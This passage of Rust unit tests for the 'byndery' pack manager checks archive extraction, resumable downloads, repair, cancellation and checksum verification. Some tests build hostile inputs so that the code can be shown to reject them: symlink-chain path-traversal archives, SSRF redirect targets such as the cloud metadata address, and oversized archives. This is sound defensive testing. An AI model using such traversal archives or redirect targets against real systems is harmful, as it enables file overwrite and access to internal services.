    fn extract_all_formats_and_repair_preserves_extra_files() {
        let tmp = std::env::temp_dir().join(format!("byndery-extract-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).unwrap();
        let tok = AtomicBool::new(false);

        // 1. tar.zst with hard link (like MSYS2 git-core) + repair overlay preserving extra files
        let src = tmp.join("msys-src");
        std::fs::create_dir_all(src.join("usr/bin")).unwrap();
        std::fs::create_dir_all(src.join("etc/pacman.d")).unwrap();
        std::fs::write(src.join("usr/bin/zsh.exe"), "zsh-base").unwrap();
        std::fs::write(src.join("usr/bin/git.exe"), "git-base").unwrap();
        std::fs::hard_link(src.join("usr/bin/git.exe"), src.join("usr/bin/git-upload-pack.exe")).unwrap();
        std::fs::write(src.join("etc/nsswitch.conf"), "db_home: cygwin desc\n").unwrap();
        std::fs::write(src.join("etc/fstab"), "# fstab\n").unwrap();
        std::fs::write(src.join("etc/pacman.d/mirrorlist.msys"), "Server = https://repo.msys2.org/msys/$arch/\n").unwrap();
        std::fs::write(src.join("etc/pacman.d/mirrorlist.ucrt64"), "Server = https://repo.msys2.org/mingw/ucrt64/\n").unwrap();

        let zst_archive = tmp.join("msys.tar.zst");
        {
            let f = std::fs::File::create(&zst_archive).unwrap();
            let enc = zstd::stream::write::Encoder::new(f, 3).unwrap().auto_finish();
            let mut b = tar::Builder::new(enc);
            b.append_dir_all(".", &src).unwrap();
            b.into_inner().unwrap();
        }

        let live = tmp.join("live-msys");
        extract_tar_zst(&zst_archive, &live, &tok, &|_| {}).unwrap();
        msys2_configure(&live, "2026.09.27", "china", "").unwrap();

        assert_eq!(std::fs::read_to_string(live.join("usr/bin/git-upload-pack.exe")).unwrap(), "git-base");
        assert!(std::fs::read_to_string(live.join("etc/nsswitch.conf")).unwrap().contains("db_home: windows"));
        assert!(std::fs::read_to_string(live.join("etc/fstab")).unwrap().contains("usertemp"));
        assert!(std::fs::read_to_string(live.join("etc/pacman.d/mirrorlist.msys"))
            .unwrap()
            .starts_with("Server = https://mirrors.tuna.tsinghua.edu.cn/msys2/msys/$arch/"));
        assert_eq!(std::fs::read_to_string(live.join(MSYS_BASE_STAMP)).unwrap().trim(), "2026.09.27");

        // Damage base file + add user file -> repair restores base and keeps user file!
        std::fs::remove_file(live.join("usr/bin/zsh.exe")).unwrap();
        std::fs::write(live.join("usr/bin/jq.exe"), "user-added-pkg").unwrap();

        let stage = tmp.join("repair-stage");
        extract_tar_zst(&zst_archive, &stage, &tok, &|_| {}).unwrap();
        overlay_dir(&stage, &live).unwrap();

        assert_eq!(std::fs::read_to_string(live.join("usr/bin/zsh.exe")).unwrap(), "zsh-base");
        assert_eq!(std::fs::read_to_string(live.join("usr/bin/jq.exe")).unwrap(), "user-added-pkg");

        // 2. tar.gz extraction
        let gz_archive = tmp.join("tool.tar.gz");
        {
            let f = std::fs::File::create(&gz_archive).unwrap();
            let gz = flate2::write::GzEncoder::new(f, flate2::Compression::default());
            let mut b = tar::Builder::new(gz);
            let mut hdr = tar::Header::new_gnu();
            let payload = b"#!/bin/sh\necho hi\n";
            hdr.set_size(payload.len() as u64);
            hdr.set_mode(0o755);
            hdr.set_cksum();
            b.append_data(&mut hdr, "tool-1.0/mytool", &payload[..]).unwrap();
            b.into_inner().unwrap().finish().unwrap();
        }
        let gz_dst = tmp.join("gz-out");
        extract_tar_gz(&gz_archive, &gz_dst, &tok, &|_| {}).unwrap();
        assert_eq!(std::fs::read_to_string(gz_dst.join("tool-1.0/mytool")).unwrap(), "#!/bin/sh\necho hi\n");

        // 3. zip extraction
        let zip_archive = tmp.join("font.zip");
        {
            let f = std::fs::File::create(&zip_archive).unwrap();
            let mut w = zip::ZipWriter::new(f);
            let opts = zip::write::SimpleFileOptions::default();
            w.start_file("DemoFont-Regular.ttf", opts).unwrap();
            w.write_all(b"fake-ttf").unwrap();
            w.finish().unwrap();
        }
        let zip_dst = tmp.join("zip-out/fonts");
        extract_zip(&zip_archive, &zip_dst, &tok, &|_| {}).unwrap();
        assert_eq!(std::fs::read_to_string(zip_dst.join("DemoFont-Regular.ttf")).unwrap(), "fake-ttf");

        // 4. raw file extraction
        let raw_src = tmp.join("jq-download");
        std::fs::write(&raw_src, b"raw-binary").unwrap();
        let raw_dst = tmp.join("raw-out");
        extract_raw(&raw_src, &raw_dst, "jq", true, &tok).unwrap();
        assert_eq!(std::fs::read_to_string(raw_dst.join("jq")).unwrap(), "raw-binary");

        // 5. clink_configure post-install step
        let clink_dir = tmp.join("clink-pack");
        clink_configure(&clink_dir).unwrap();
        let lua_file = clink_dir.join("scripts/byndery_osc.lua");
        assert!(lua_file.is_file());
        let lua_src = std::fs::read_to_string(&lua_file).unwrap();
        assert!(lua_src.contains("633;E;"));
        assert!(lua_src.contains("133;C"));

        let _ = std::fs::remove_dir_all(tmp);
    }

    #[tokio::test]
    async fn custom_pack_add_install_resumable_uninstall_and_remove() {
        let tmp = std::env::temp_dir().join(format!("byndery-packmgr-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).unwrap();
        let dirs = test_dirs(&tmp);

        // Build a valid zip payload containing `demo` binary.
        let payload_zip_path = tmp.join("serve.zip");
        {
            let f = std::fs::File::create(&payload_zip_path).unwrap();
            let mut w = zip::ZipWriter::new(f);
            let opts = zip::write::SimpleFileOptions::default();
            w.start_file(exe_name("demo"), opts).unwrap();
            w.write_all(b"#!/bin/sh\necho demo\n").unwrap();
            w.finish().unwrap();
        }
        let payload_bytes = std::fs::read(&payload_zip_path).unwrap();
        let digest = hex::encode(Sha256::digest(&payload_bytes));

        // Spin up a local HTTP/1.1 server supporting Range requests.
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let bytes_for_srv = payload_bytes.clone();
        let srv = tokio::spawn(async move {
            loop {
                let Ok((mut sock, _)) = listener.accept().await else { break };
                let data = bytes_for_srv.clone();
                tokio::spawn(async move {
                    let mut req_buf = [0u8; 2048];
                    let n = sock.read(&mut req_buf).await.unwrap_or(0);
                    let req = String::from_utf8_lossy(&req_buf[..n]);
                    let range_start: Option<usize> = req
                        .lines()
                        .find(|l| l.to_ascii_lowercase().starts_with("range:"))
                        .and_then(|l| l.split('=').nth(1))
                        .and_then(|r| r.split('-').next())
                        .and_then(|s| s.trim().parse().ok());
                    if let Some(start) = range_start {
                        if start < data.len() {
                            let slice = &data[start..];
                            let hdr = format!(
                                "HTTP/1.1 206 Partial Content\r\nContent-Length: {}\r\nContent-Range: bytes {}-{}/{}\r\nConnection: close\r\n\r\n",
                                slice.len(),
                                start,
                                data.len() - 1,
                                data.len()
                            );
                            let _ = sock.write_all(hdr.as_bytes()).await;
                            let _ = sock.write_all(slice).await;
                            return;
                        }
                    }
                    let hdr = format!(
                        "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        data.len()
                    );
                    let _ = sock.write_all(hdr.as_bytes()).await;
                    let _ = sock.write_all(&data).await;
                });
            }
        });

        let mut manifest = sample_custom_manifest(
            "demo-cli",
            &format!("http://{addr}/demo.zip"),
            &digest,
            PackArchiveFormat::Zip,
        );
        manifest.platforms.get_mut("any").unwrap().artifacts[0].filename = "demo.zip".into();
        manifest.platforms.get_mut("any").unwrap().artifacts[0].size = payload_bytes.len() as u64;
        let manifest_file = tmp.join("demo-manifest.json");
        std::fs::write(&manifest_file, serde_json::to_string_pretty(&manifest).unwrap()).unwrap();

        let mgr = PackManager::new();

        // Add custom pack from local JSON file.
        let added = mgr.add_custom(&dirs, manifest_file.to_str().unwrap()).await.unwrap();
        assert!(!added.manifest.official);
        assert!(!added.installed);
        assert!(mgr.list(&dirs).iter().any(|p| p.manifest.id == "demo-cli"));

        // Seed a partial `.part` file to verify resumable Range download!
        let dl_dir = dirs.packs_dir().join(".downloads").join("demo-cli");
        std::fs::create_dir_all(&dl_dir).unwrap();
        std::fs::write(dl_dir.join("demo.zip.part"), &payload_bytes[..payload_bytes.len() / 2]).unwrap();

        let stages = Arc::new(Mutex::new(Vec::<PackStage>::new()));
        let stages_cb = stages.clone();
        let installed = mgr
            .install(&dirs, "demo-cli", "global", "", move |ev| {
                stages_cb.lock().unwrap().push(ev.stage);
            })
            .await
            .unwrap();

        assert!(installed.installed);
        assert!(installed.healthy);
        assert_eq!(installed.installed_version.as_deref(), Some("1.2.3"));
        assert!(dirs.packs_bin_dir().join(exe_name("demo")).exists());
        assert!(stages.lock().unwrap().contains(&PackStage::Verifying));
        assert!(stages.lock().unwrap().contains(&PackStage::Done));

        // Uninstall removes pack dir and linked binary.
        let uninstalled = mgr.uninstall(&dirs, "demo-cli").await.unwrap();
        assert!(!uninstalled.installed);
        assert!(!dirs.pack_dir("demo-cli").exists());
        assert!(!dirs.packs_bin_dir().join(exe_name("demo")).exists());

        // Remove custom pack removes it from catalog; official packs cannot be removed.
        mgr.remove_custom(&dirs, "demo-cli").unwrap();
        assert!(!mgr.list(&dirs).iter().any(|p| p.manifest.id == "demo-cli"));
        assert!(mgr.remove_custom(&dirs, "starship").is_err());

        srv.abort();
        let _ = std::fs::remove_dir_all(tmp);
    }

    #[tokio::test]
    async fn pack_manager_repair_preserves_extra_and_cancel_aborts() {
        let tmp = std::env::temp_dir().join(format!("byndery-repair-cancel-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).unwrap();
        let dirs = test_dirs(&tmp);

        let payload_zip_path = tmp.join("rep.zip");
        {
            let f = std::fs::File::create(&payload_zip_path).unwrap();
            let mut w = zip::ZipWriter::new(f);
            let opts = zip::write::SimpleFileOptions::default();
            w.start_file(exe_name("demo"), opts).unwrap();
            w.write_all(b"base-demo").unwrap();
            w.finish().unwrap();
        }
        let payload_bytes = std::fs::read(&payload_zip_path).unwrap();
        let digest = hex::encode(Sha256::digest(&payload_bytes));

        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let bytes_for_srv = payload_bytes.clone();
        let srv = tokio::spawn(async move {
            loop {
                let Ok((mut sock, _)) = listener.accept().await else { break };
                let data = bytes_for_srv.clone();
                tokio::spawn(async move {
                    let mut req_buf = [0u8; 1024];
                    let n = sock.read(&mut req_buf).await.unwrap_or(0);
                    let req = String::from_utf8_lossy(&req_buf[..n]);
                    if req.starts_with("GET /slow.zip ") {
                        let hdr = "HTTP/1.1 200 OK\r\nContent-Length: 1000000\r\nConnection: close\r\n\r\n";
                        let _ = sock.write_all(hdr.as_bytes()).await;
                        for _ in 0..200 {
                            if sock.write_all(&[b'x'; 512]).await.is_err() {
                                break;
                            }
                            tokio::time::sleep(Duration::from_millis(25)).await;
                        }
                        return;
                    }
                    let hdr = format!(
                        "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        data.len()
                    );
                    let _ = sock.write_all(hdr.as_bytes()).await;
                    let _ = sock.write_all(&data).await;
                });
            }
        });

        let mgr = Arc::new(PackManager::new());

        // 1. Install, damage base file, add user file, then repair via PackManager::repair().
        let mut m1 = sample_custom_manifest("rep-pack", &format!("http://{addr}/rep.zip"), &digest, PackArchiveFormat::Zip);
        m1.platforms.get_mut("any").unwrap().artifacts[0].filename = "rep.zip".into();
        m1.platforms.get_mut("any").unwrap().artifacts[0].size = payload_bytes.len() as u64;
        let mf1 = tmp.join("rep.json");
        std::fs::write(&mf1, serde_json::to_string(&m1).unwrap()).unwrap();
        mgr.add_custom(&dirs, mf1.to_str().unwrap()).await.unwrap();
        mgr.install(&dirs, "rep-pack", "global", "", |_| {}).await.unwrap();

        let pack_dir = dirs.pack_dir("rep-pack");
        std::fs::remove_file(pack_dir.join(exe_name("demo"))).unwrap();
        std::fs::write(pack_dir.join("user-extra.txt"), "keep-me").unwrap();
        assert!(!mgr.status_for(&dirs, "rep-pack").unwrap().healthy);

        let repaired = mgr.repair(&dirs, "rep-pack", "global", "", |_| {}).await.unwrap();
        assert!(repaired.healthy);
        assert_eq!(std::fs::read_to_string(pack_dir.join(exe_name("demo"))).unwrap(), "base-demo");
        assert_eq!(std::fs::read_to_string(pack_dir.join("user-extra.txt")).unwrap(), "keep-me");

        // 2. Cancellation aborts slow download cleanly and emits Cancelled stage.
        let slow_sha = "0".repeat(64);
        let mut m2 = sample_custom_manifest("slow-pack", &format!("http://{addr}/slow.zip"), &slow_sha, PackArchiveFormat::Zip);
        m2.platforms.get_mut("any").unwrap().artifacts[0].filename = "slow.zip".into();
        m2.platforms.get_mut("any").unwrap().artifacts[0].size = 1_000_000;
        let mf2 = tmp.join("slow.json");
        std::fs::write(&mf2, serde_json::to_string(&m2).unwrap()).unwrap();
        mgr.add_custom(&dirs, mf2.to_str().unwrap()).await.unwrap();

        let mgr_cancel = mgr.clone();
        tokio::spawn(async move {
            tokio::time::sleep(Duration::from_millis(80)).await;
            mgr_cancel.cancel("slow-pack");
        });
        let saw_cancelled = Arc::new(AtomicBool::new(false));
        let flag = saw_cancelled.clone();
        let res = mgr
            .install(&dirs, "slow-pack", "global", "", move |ev| {
                if ev.stage == PackStage::Cancelled {
                    flag.store(true, Ordering::SeqCst);
                }
            })
            .await;
        assert!(res.is_err());
        assert!(saw_cancelled.load(Ordering::SeqCst));

        srv.abort();
        let _ = std::fs::remove_dir_all(tmp);
    }

    #[test]
    fn symlink_chain_escape_and_downstream_symlink_traversal_rejected() {
        let tmp = std::env::temp_dir().join(format!("byndery-symchain-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).unwrap();
        let tok = AtomicBool::new(false);

        // 1. Forward-order symlink chain:
        //    a/b/c/l1 -> ../../.. (inside dest)
        //    a/b/c/l2 -> l1/../../.. (escapes dest via l1!)
        let chain_fwd = tmp.join("chain-fwd.tar.gz");
        {
            let f = std::fs::File::create(&chain_fwd).unwrap();
            let gz = flate2::write::GzEncoder::new(f, flate2::Compression::default());
            let mut b = tar::Builder::new(gz);
            let mut h1 = tar::Header::new_gnu();
            h1.set_entry_type(tar::EntryType::Symlink);
            h1.set_size(0);
            h1.set_mode(0o777);
            h1.set_cksum();
            b.append_link(&mut h1, "a/b/c/l1", "../../..").unwrap();

            let mut h2 = tar::Header::new_gnu();
            h2.set_entry_type(tar::EntryType::Symlink);
            h2.set_size(0);
            h2.set_mode(0o777);
            h2.set_cksum();
            b.append_link(&mut h2, "a/b/c/l2", "l1/../../..").unwrap();
            b.into_inner().unwrap().finish().unwrap();
        }
        let dst_fwd = tmp.join("out-fwd");
        std::fs::create_dir_all(&dst_fwd).unwrap();
        assert!(extract_tar_gz(&chain_fwd, &dst_fwd, &tok, &|_| {}).is_err());

        // 2. Reverse-order symlink chain: l2 arrives before l1 -> caught by post-pass validation!
        let chain_rev = tmp.join("chain-rev.tar.gz");
        {
            let f = std::fs::File::create(&chain_rev).unwrap();
            let gz = flate2::write::GzEncoder::new(f, flate2::Compression::default());
            let mut b = tar::Builder::new(gz);
            let mut h2 = tar::Header::new_gnu();
            h2.set_entry_type(tar::EntryType::Symlink);
            h2.set_size(0);
            h2.set_mode(0o777);
            h2.set_cksum();
            b.append_link(&mut h2, "a/b/c/l2", "l1/../../..").unwrap();

            let mut h1 = tar::Header::new_gnu();
            h1.set_entry_type(tar::EntryType::Symlink);
            h1.set_size(0);
            h1.set_mode(0o777);
            h1.set_cksum();
            b.append_link(&mut h1, "a/b/c/l1", "../../..").unwrap();
            b.into_inner().unwrap().finish().unwrap();
        }
        let dst_rev = tmp.join("out-rev");
        std::fs::create_dir_all(&dst_rev).unwrap();
        assert!(extract_tar_gz(&chain_rev, &dst_rev, &tok, &|_| {}).is_err());

        #[cfg(unix)]
        {
            let outside_dir = tmp.join("outside");
            std::fs::create_dir_all(&outside_dir).unwrap();
            let outside_file = outside_dir.join("secret.txt");
            std::fs::write(&outside_file, "do-not-touch").unwrap();

            // 3. overlay_dir refuses to descend into symlinked dir in dst.
            let src = tmp.join("ov-src");
            std::fs::create_dir_all(src.join("etc")).unwrap();
            std::fs::write(src.join("etc/pwn.txt"), "evil").unwrap();
            let dst = tmp.join("ov-dst");
            std::fs::create_dir_all(&dst).unwrap();
            std::os::unix::fs::symlink(&outside_dir, dst.join("etc")).unwrap();
            assert!(overlay_dir(&src, &dst).is_err());
            assert!(!outside_dir.join("pwn.txt").exists());

            // 4. find_binary_in_dir refuses symlinks pointing outside pack_dir.
            let bin_pack = tmp.join("bin-pack");
            std::fs::create_dir_all(&bin_pack).unwrap();
            std::os::unix::fs::symlink(&outside_file, bin_pack.join("evilbin")).unwrap();
            assert!(find_binary_in_dir(&bin_pack, "evilbin", 3).is_none());

            // 5. msys2_configure refuses to write through symlinked etc/fstab.
            let msys_pack = tmp.join("msys-sym");
            std::fs::create_dir_all(msys_pack.join("etc")).unwrap();
            std::os::unix::fs::symlink(&outside_file, msys_pack.join("etc/fstab")).unwrap();
            assert!(msys2_configure(&msys_pack, "1.0", "global", "").is_err());
            assert_eq!(std::fs::read_to_string(&outside_file).unwrap(), "do-not-touch");
        }

        let _ = std::fs::remove_dir_all(tmp);
    }

    #[test]
    fn root_extracted_fzf_binary_materializes_into_bin_for_health_check() {
        let tmp = std::env::temp_dir().join(format!("byndery-fzf-bin-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).unwrap();
        let tok = AtomicBool::new(false);

        // Simulate junegunn/fzf archive where `fzf` sits directly at archive root.
        let fzf_zip = tmp.join("fzf.zip");
        {
            let f = std::fs::File::create(&fzf_zip).unwrap();
            let mut w = zip::ZipWriter::new(f);
            let opts = zip::write::SimpleFileOptions::default();
            w.start_file(exe_name("fzf"), opts).unwrap();
            w.write_all(b"#!/bin/sh\necho fzf\n").unwrap();
            w.finish().unwrap();
        }

        let staging = tmp.join("staging");
        std::fs::create_dir_all(&staging).unwrap();
        extract_zip(&fzf_zip, &staging, &tok, &|_| {}).unwrap();
        materialize_staged_bins(&staging, &["fzf".into()]).unwrap();

        // Both `<staging>/fzf` AND `<staging>/bin/fzf` exist, so cli-essentials health check passes!
        assert!(staging.join(exe_name("fzf")).is_file());
        assert!(staging.join("bin").join(exe_name("fzf")).is_file());
        let missing = check_health(&staging, &["bin/fzf".into()]);
        assert!(missing.is_empty(), "expected bin/fzf healthy, missing: {missing:?}");

        let _ = std::fs::remove_dir_all(tmp);
    }

    #[tokio::test]
    async fn official_pack_empty_sha256_fetches_sidecar_and_fails_closed_when_missing() {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let payload = b"official-pack-payload".to_vec();
        let digest = hex::encode(Sha256::digest(&payload));
        let digest_srv = digest.clone();

        let srv = tokio::spawn(async move {
            loop {
                let Ok((mut sock, _)) = listener.accept().await else { break };
                let d = digest_srv.clone();
                tokio::spawn(async move {
                    let mut buf = [0u8; 1024];
                    let n = sock.read(&mut buf).await.unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]);
                    if req.starts_with("GET /good.tar.zst.sha256 ") {
                        let body = format!("{d}  good.tar.zst\n");
                        let resp = format!(
                            "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                            body.len()
                        );
                        let _ = sock.write_all(resp.as_bytes()).await;
                    } else {
                        let resp = "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
                        let _ = sock.write_all(resp.as_bytes()).await;
                    }
                });
            }
        });

        let client = build_http_client();
        let tok = AtomicBool::new(false);

        let mut official_manifest = sample_custom_manifest(
            "official-demo",
            &format!("http://{addr}/good.tar.zst"),
            "",
            PackArchiveFormat::TarZst,
        );
        official_manifest.official = true;
        official_manifest.platforms.get_mut("any").unwrap().artifacts[0].filename =
            "good.tar.zst".into();

        // 1. Official pack with empty sha256 resolves digest from `.sha256` sidecar.
        let art_ok = &official_manifest.platforms["any"].artifacts[0];
        let resolved = resolve_expected_sha256(&client, &official_manifest, art_ok, &tok)
            .await
            .unwrap();
        assert_eq!(resolved, digest);

        // 2. Official pack whose `.sha256` sidecar returns 404 MUST fail closed!
        let mut art_missing = art_ok.clone();
        art_missing.filename = "missing.tar.zst".into();
        art_missing
            .urls
            .insert("global".into(), format!("http://{addr}/missing.tar.zst"));
        assert!(resolve_expected_sha256(&client, &official_manifest, &art_missing, &tok)
            .await
            .is_err());

        // 3. Official pack whose `global` URL is a third-party proxy MUST fail closed!
        let mut art_proxy = art_ok.clone();
        art_proxy.urls.insert(
            "global".into(),
            "https://ghfast.top/https://github.com/a/b/releases/download/v1/good.tar.zst".into(),
        );
        assert!(resolve_expected_sha256(&client, &official_manifest, &art_proxy, &tok)
            .await
            .is_err());

        srv.abort();
    }

    #[test]
    fn redirect_policy_forbids_downgrade_and_private_or_loopback_ips() {
        let https_origin = vec![url::Url::parse("https://github.com/release/a.zip").unwrap()];

        // Allowed public HTTPS redirect
        let pub_next = url::Url::parse("https://objects.githubusercontent.com/blob/a.zip").unwrap();
        assert!(check_redirect_allowed(&https_origin, &pub_next, false).is_ok());

        // HTTPS -> HTTP downgrade MUST fail even in test mode
        let downgrade = url::Url::parse("http://objects.githubusercontent.com/blob/a.zip").unwrap();
        assert!(check_redirect_allowed(&https_origin, &downgrade, false).is_err());
        assert!(check_redirect_allowed(&https_origin, &downgrade, true).is_err());

        // Loopback & private network addresses MUST be rejected when not in loopback test mode
        for forbidden in [
            "https://127.0.0.1/evil",
            "https://[::1]/evil",
            "https://169.254.169.254/latest/meta-data/",
            "https://10.0.0.1/internal",
            "https://192.168.1.10/internal",
            "https://172.16.0.5/internal",
            "https://localhost/internal",
            "https://[::ffff:127.0.0.1]/evil",
        ] {
            let u = url::Url::parse(forbidden).unwrap();
            assert!(
                check_redirect_allowed(&https_origin, &u, false).is_err(),
                "expected redirect to {forbidden} to be rejected"
            );
        }
    }

    #[test]
    fn archive_extraction_caps_uncompressed_bytes_and_entry_count() {
        let tmp = std::env::temp_dir().join(format!("byndery-bomb-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).unwrap();
        let tok = AtomicBool::new(false);

        // 1. Zip exceeding byte limit
        let big_zip = tmp.join("big.zip");
        {
            let f = std::fs::File::create(&big_zip).unwrap();
            let mut w = zip::ZipWriter::new(f);
            let opts = zip::write::SimpleFileOptions::default();
            w.start_file("payload.bin", opts).unwrap();
            w.write_all(&vec![b'A'; 4096]).unwrap();
            w.finish().unwrap();
        }
        let dst1 = tmp.join("zip-bytes");
        std::fs::create_dir_all(&dst1).unwrap();
        assert!(extract_zip_with_limits(&big_zip, &dst1, &tok, &|_| {}, 1024, 100).is_err());

        // 2. Zip exceeding entry count limit
        let many_zip = tmp.join("many.zip");
        {
            let f = std::fs::File::create(&many_zip).unwrap();
            let mut w = zip::ZipWriter::new(f);
            let opts = zip::write::SimpleFileOptions::default();
            for i in 0..6 {
                w.start_file(format!("f{i}.txt"), opts).unwrap();
                w.write_all(b"x").unwrap();
            }
            w.finish().unwrap();
        }
        let dst2 = tmp.join("zip-entries");
        std::fs::create_dir_all(&dst2).unwrap();
        assert!(extract_zip_with_limits(&many_zip, &dst2, &tok, &|_| {}, 1024 * 1024, 5).is_err());

        // 3. Tar exceeding byte limit and entry limit
        let tar_path = tmp.join("bomb.tar.gz");
        {
            let f = std::fs::File::create(&tar_path).unwrap();
            let gz = flate2::write::GzEncoder::new(f, flate2::Compression::default());
            let mut b = tar::Builder::new(gz);
            for i in 0..4 {
                let mut hdr = tar::Header::new_gnu();
                let data = vec![b'Z'; 512];
                hdr.set_size(data.len() as u64);
                hdr.set_mode(0o644);
                hdr.set_cksum();
                b.append_data(&mut hdr, format!("f{i}.bin"), &data[..]).unwrap();
            }
            b.into_inner().unwrap().finish().unwrap();
        }
        let dst3 = tmp.join("tar-bytes");
        std::fs::create_dir_all(&dst3).unwrap();
        let f1 = std::fs::File::open(&tar_path).unwrap();
        assert!(extract_tar_stream_with_limits(
            flate2::read::GzDecoder::new(f1),
            &dst3,
            &tok,
            &|_| {},
            1024,
            100
        )
        .is_err());

        let dst4 = tmp.join("tar-entries");
        std::fs::create_dir_all(&dst4).unwrap();
        let f2 = std::fs::File::open(&tar_path).unwrap();
        assert!(extract_tar_stream_with_limits(
            flate2::read::GzDecoder::new(f2),
            &dst4,
            &tok,
            &|_| {},
            1024 * 1024,
            3
        )
        .is_err());

        let _ = std::fs::remove_dir_all(tmp);
    }

    #[tokio::test]
    async fn china_mirror_sha256_fallback_and_installed_inventory() {
        let tmp = std::env::temp_dir().join(format!("byndery-pack-inv-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).unwrap();
        let dirs = test_dirs(&tmp);

        // 1. ISO-8601 timestamp parsing round-trip.
        let parsed = parse_iso8601_utc_ms("2026-12-08T08:30:00Z").unwrap();
        assert_eq!(parsed, 1_796_718_600_000);

        // 2. China mirror `.sha256` fallback when `global` returns 503/unreachable.
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let digest = hex::encode(Sha256::digest(b"mirror-payload"));
        let d_srv = digest.clone();
        let srv = tokio::spawn(async move {
            loop {
                let Ok((mut sock, _)) = listener.accept().await else { break };
                let d = d_srv.clone();
                tokio::spawn(async move {
                    let mut buf = [0u8; 1024];
                    let n = sock.read(&mut buf).await.unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]);
                    if req.starts_with("GET /mirror/pack.tar.zst.sha256 ") {
                        let body = format!("{d}  pack.tar.zst\n");
                        let resp = format!(
                            "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
                            body.len()
                        );
                        let _ = sock.write_all(resp.as_bytes()).await;
                    } else {
                        let resp = "HTTP/1.1 503 Service Unavailable\r\nContent-Length: 0\r\nConnection: close\r\n\r\n";
                        let _ = sock.write_all(resp.as_bytes()).await;
                    }
                });
            }
        });

        let client = build_http_client();
        let tok = AtomicBool::new(false);
        let mut official = sample_custom_manifest(
            "official-mirror",
            &format!("http://{addr}/global/pack.tar.zst"),
            "",
            PackArchiveFormat::TarZst,
        );
        official.official = true;
        let art = &mut official.platforms.get_mut("any").unwrap().artifacts[0];
        art.filename = "pack.tar.zst".into();
        art.urls
            .insert("china".into(), format!("http://{addr}/mirror/pack.tar.zst"));
        let art_ref = &official.platforms["any"].artifacts[0];

        // Global preset fails closed because global returned 503.
        assert!(
            resolve_expected_sha256_with_mirror(&client, &official, art_ref, "global", "", &tok)
                .await
                .is_err()
        );
        // China preset falls back to the China mirror `.sha256` sidecar.
        let got =
            resolve_expected_sha256_with_mirror(&client, &official, art_ref, "china", "", &tok)
                .await
                .unwrap();
        assert_eq!(got, digest);
        srv.abort();

        // 3. Installed inventory reports installedAt, installedSizeBytes, downloadSizeBytes, and installedItems.
        let p10k_dir = dirs.pack_dir("zsh-powerlevel10k");
        std::fs::create_dir_all(p10k_dir.join("powerlevel10k")).unwrap();
        std::fs::create_dir_all(p10k_dir.join("zsh-plugins/zsh-autosuggestions")).unwrap();
        std::fs::create_dir_all(p10k_dir.join("zsh-plugins/zsh-syntax-highlighting")).unwrap();
        std::fs::write(p10k_dir.join("powerlevel10k/powerlevel10k.zsh-theme"), "# p10k").unwrap();
        std::fs::write(
            p10k_dir.join("zsh-plugins/zsh-autosuggestions/zsh-autosuggestions.zsh"),
            "# auto",
        )
        .unwrap();
        std::fs::write(
            p10k_dir.join("zsh-plugins/zsh-syntax-highlighting/zsh-syntax-highlighting.zsh"),
            "# hl",
        )
        .unwrap();
        write_receipt(
            &p10k_dir,
            &InstalledReceipt {
                id: "zsh-powerlevel10k".into(),
                version: "1.0.0".into(),
                installed_at: "2026-12-08T08:30:00Z".into(),
                installed_at_ms: Some(1_796_718_600_000),
                linked_bins: vec![],
            },
        )
        .unwrap();

        let mgr = PackManager::new();
        let status = mgr.status_for(&dirs, "zsh-powerlevel10k").unwrap();
        assert!(status.installed);
        assert!(status.healthy);
        assert_eq!(status.installed_at, Some(1_796_718_600_000));
        assert!(status.installed_size_bytes.unwrap_or(0) > 0);
        assert_eq!(status.download_size_bytes, Some(4_500_000));
        let items = status.installed_items.expect("installedItems");
        assert!(items.iter().any(|i| i.kind == "prompt" && i.label == "Powerlevel10k" && i.active == Some(true)));
        assert!(items.iter().any(|i| i.kind == "plugin" && i.label == "zsh-autosuggestions"));
        assert!(items.iter().any(|i| i.kind == "plugin" && i.label == "zsh-syntax-highlighting"));

        let _ = std::fs::remove_dir_all(tmp);
    }

    #[test]
    fn language_manifest_validation_stays_strict_for_custom_packs() {
        let valid_sha = "b".repeat(64);
        // Third-party custom language pack with empty artifacts MUST be rejected even with materialize_language_pack.
        let mut custom_empty = sample_custom_manifest(
            "custom-lang",
            "https://example.com/lang.zip",
            &valid_sha,
            PackArchiveFormat::Zip,
        );
        custom_empty.kind = PackKind::Language;
        custom_empty.platforms.get_mut("any").unwrap().artifacts.clear();
        custom_empty.platforms.get_mut("any").unwrap().post_install_steps =
            Some(vec!["materialize_language_pack".into()]);
        assert!(validate_manifest(&custom_empty).is_err());

        // Custom language pack with valid HTTPS artifact + 64-hex SHA-256 + provides.lsp is accepted.
        let mut custom_valid = sample_custom_manifest(
            "custom-lsp",
            "https://example.com/custom-lsp.zip",
            &valid_sha,
            PackArchiveFormat::Zip,
        );
        custom_valid.kind = PackKind::Language;
        custom_valid.provides.lsp = Some(vec![PackLspSpec {
            id: "my-lsp".into(),
            name: "My LSP".into(),
            command: "my-lsp-server".into(),
            args: vec!["--stdio".into()],
            language_ids: vec!["mylang".into()],
            extensions: vec!["mlg".into()],
            root_markers: vec!["mylang.toml".into()],
            install_command: None,
            homepage: None,
        }]);
        assert!(validate_manifest(&custom_valid).is_ok());

        // Grammar file path traversal MUST be rejected.
